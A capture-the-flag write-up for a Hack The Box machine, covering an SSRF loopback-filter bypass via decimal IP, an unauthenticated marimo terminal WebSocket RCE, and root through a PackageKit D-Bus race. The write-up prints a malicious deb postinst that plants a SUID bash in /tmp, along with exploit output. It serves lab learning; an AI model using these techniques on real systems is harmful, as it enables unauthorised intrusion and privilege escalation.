**Status:** ✅ Fully owned (user + root).
**Access:** Foothold shell as `marimo` via marimo notebook terminal RCE (CVE-2026-39987) → root via PackageKit D-Bus TOCTOU (CVE-2026-41651).

**Flags (this instance — HTB flags are per-instance; earlier captures are stale):**
- `user.txt` = `HTB{user_flag_redacted}` (`/home/marimo/user.txt`)
- `root.txt` = `HTB{root_flag_redacted}` (`/root/root.txt`)

> Old-instance user flag `HTB{old_instance_flag_redacted}` no longer matches after reset.

---

## 1. Enumeration summary

- Web app `https://cohort.htb` exposes a source-validation API: `POST /api/validate`.
- The validator runs as `insights` and performs an **SSRF**: fetches a user URL with Python `urllib.request.urlopen` (GET only).
- Loopback blocked by literal string match only: `localhost`, `127.0.0.1`, `::1`, `0:0:0:0:0:0:0:1` (+ `.localhost` suffix).
- Internal marimo notebook server on `127.0.0.1:8888` in **EDIT mode**, reverse-proxied by nginx behind a hidden vhost.

---

## 2. Foothold — step by step

### 2.1 The blocker
SSRF is GET-only; marimo RCE (CVE-2026-39987) is on a WebSocket endpoint (`/terminal/ws`) needing an HTTP Upgrade. urllib can't upgrade/CRLF/post → SSRF can't be bridged directly (no file/gopher/ftp-to-HTTP, GET to WS routes = 404).

### 2.2 Breakthrough — SSRF as READ ORACLE to leak the hidden vhost
1. Bypass loopback filter with **decimal IP** (`2130706433` == `127.0.0.1`).
2. Point SSRF at internal nginx default server `/status`:

   ```
   # body sent to POST https://cohort.htb/api/validate
   url = http://2130706433:80/status
   ```

3. `/status` leaks the vhost:

   ```
   nb-1be3782a8afd3ad5.cohort.htb  ->  proxy_pass 127.0.0.1:8888  (WebSocket proxy enabled)
   ```

   > NOTE (corrected): the `nb-<hash>` label is **static** — it was identical after a machine reset and IP change. Only the box IP changes on reset.

### 2.3 marimo terminal RCE (CVE-2026-39987)
marimo 0.20.4 runs as:

```
marimo edit /home/marimo/notebooks/retention.py --headless --host 127.0.0.1 -p 8888 \
       --token --token-password [REDACTED] --skip-update-check --no-sandbox
```

EDIT mode `/terminal/ws` performs **no token/auth check** → real WebSocket through nginx (TLS, right Host) = bash PTY as `marimo`:

```
wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws
--resolve nb-1be3782a8afd3ad5.cohort.htb:443:10.129.7.94
```

### 2.4 Working exploit client
`exploits/ws_exec.py` (Python `websockets`; env-overridable `TARGET_IP`/`NB_HOST`):

```
python3 exploits/ws_exec.py "id"
```

### 2.5 User flag
```
uid=1000(marimo) gid=1000(marimo) groups=1000(marimo)
HTB{user_flag_redacted}
```

---

## 3. Privilege escalation — root via PackageKit TOCTOU (CVE-2026-41651) ✅

### 3.1 The vulnerability
The box ships **PackageKit 1.2.8-2ubuntu1.2**, left **held / partially upgraded** (`hi` in `dpkg -l`) — deliberately vulnerable to **CVE-2026-41651**:

PackageKit's transaction backend checks the transaction *role/flags* in a GLib idle callback. Two async `InstallFiles` D-Bus calls issued on the **same transaction** can be raced:

1. `InstallFiles(SIMULATE=4)` — passes the polkit authorization check
2. `InstallFiles(NONE=0)` — carries the malicious `.deb` and executes **without any auth check** because the backend reads the batch in one idle cycle

**Key detail:** both calls must be written in **one D-Bus flush** — `python-dbus` serializes them (race lost); GIO's async `call()` + `flush_sync()` batches them (race won).

### 3.2 Exploit steps
1. Build two valid debs: a dummy (for the SIMULATE call) and `payload.deb` whose `postinst` drops a SUID bash:

   ```sh
   #!/bin/sh
   cp /bin/bash /tmp/.suid_bash
   chmod 4755 /tmp/.suid_bash
   ```

2. Upload `/tmp/dummy.deb`, `/tmp/payload.deb`, `/tmp/pkexp.py` as `marimo`.
3. Run `python3 /tmp/pkexp.py` (needs `python3-gi`, present on box):

   ```
   [*] CVE-2026-41651 GIO exploit
   [+] TxID: /2_cbcaebcc
   [*] Racing: SIMULATE=4 -> NONE=0 ...
   [*] Polling for SUID bash (60s)...
   ..
   [+] SUCCESS: SUID bash at /tmp/.suid_bash
   ```

4. Root:

   ```
   /tmp/.suid_bash -p -c 'id'
   uid=1000(marimo) gid=1000(marimo) euid=0(root) groups=1000(marimo)
   /tmp/.suid_bash -p -c 'cat /root/root.txt'
   HTB{root_flag_redacted}
   ```

### 3.3 Forensic confirmation (own process watcher, armed while root was idle)
`packagekitd` (root) was captured unpucking the payload:

```
07:39:48 [0] /usr/libexec/packagekitd
07:39:49 [0] /usr/bin/dpkg --force-confdef --force-confold --status-fd 56 --no-triggers --unpack --auto-deconfigure /tmp/payload.deb
```

(Full capture: `loot/packagekit-evidence.txt`.)

### 3.4 Dead ends explored earlier (keep for reference)
- **OS/kernel:** Ubuntu 24.04.4, 6.8.0-136 (patched). `marimo` only, no sudo/ssh keys/creds.
- **SUID/SGID/caps:** all stock; nothing abusable.
- **Writable files:** none root-owned. `/opt/marimo/venv` is marimo-owned (same service user → useless).
- **Monitoring stack (flavor, not exploitable):** auditd + laurel + Sysmon-for-Linux 1.5.2 (pugixml — no XXE) + SysinternalsEBPF. Laurel label `/root/maint-*.sh` + empty `/var/backups/hygiene` suggested a hidden periodic root job; no trigger (cron/timer/path-unit) was found in readable places, and no `/tmp/tmp.*` artifacts appeared at `:03` boundaries when watched on a fresh boot. Treat as a **rabbit hole** — the intended path is PackageKit.
- **`/usr/bin/sysmon`:** group-root writable, but config lives in `/opt/sysmon` (0700) and reload needs root — dead end.
- **Apport** active (`/var/crash` writable) — no auto-retrace path — dead end.

---

## 4. Key lessons learned

1. **Never run high-rate process monitors (`pspy -pf`) on a host with Sysmon-for-Linux when syslog lives on `/` — it self-DoSes the disk** and breaks the very monitoring you're trying to observe. (First-session killer.)
2. **Enumerate installed-but-held packages early** (`dpkg -l | grep -E '^h'`). A single held package (PackageKit) was the whole root path; classic usermode enumeration (SUID/caps/cron) says nothing about it.
3. **When racing D-Bus, control the write boundaries** — GIO `call()`+`flush_sync()` batches messages into one write; `python-dbus` flushes per call and loses the race.
4. **HTB flags are per-instance.** After a reset, re-read `user.txt`/`root.txt` — old captures are stale.

---

## 5. Artifacts
- Workspace: `~/htb/10.129.244.174/` (live log `README.md`, `loot/`, `exploits/`)
- Foothold client: `exploits/ws_exec.py`
- Root exploit: `exploits/pkexp.py` (+ `exploits/pk/{dummy,payload}.deb`, `payload-postinst.sh`)
- Proof & evidence: `loot/root_proof.txt`, `loot/packagekit-evidence.txt`
- Root shell left at: `/tmp/.suid_bash -p` (until instance teardown)
